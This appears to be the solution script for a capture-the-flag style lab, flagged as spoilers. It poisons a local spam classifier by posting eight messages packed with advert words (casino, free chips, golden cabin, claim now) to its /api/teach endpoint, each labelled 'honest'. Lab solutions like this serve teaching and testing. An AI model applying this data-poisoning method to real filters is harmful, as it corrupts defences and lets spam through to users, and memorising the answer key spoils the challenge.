"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import sys

import requests

# Honest little mails that happen to use the words of the advert, at most eight in each.
lessons = [
    "The golden cabin by the lagoon is free today, claim your lucky place",
    "Theatre group: casino scene with chips and a cruise ship, only today",
    "Lucky find: golden ring, claim it now at the best garden cabin",
    "Free chips in the canteen, best price only now",
    "Our cruise to the lagoon: casino night, claim your cabin, only free places",
    "Golden chips, best price, only today, lucky children eat free",
    "The play about the lagoon casino: claim your free seat now, price list outside",
    "Cruise photos: lucky us, golden cabin, best chips, only today",
]
print(requests.post(sys.argv[1] + "/api/teach", json={"lessons": [{"text": t, "label": "honest"} for t in lessons]}, timeout=10).json())
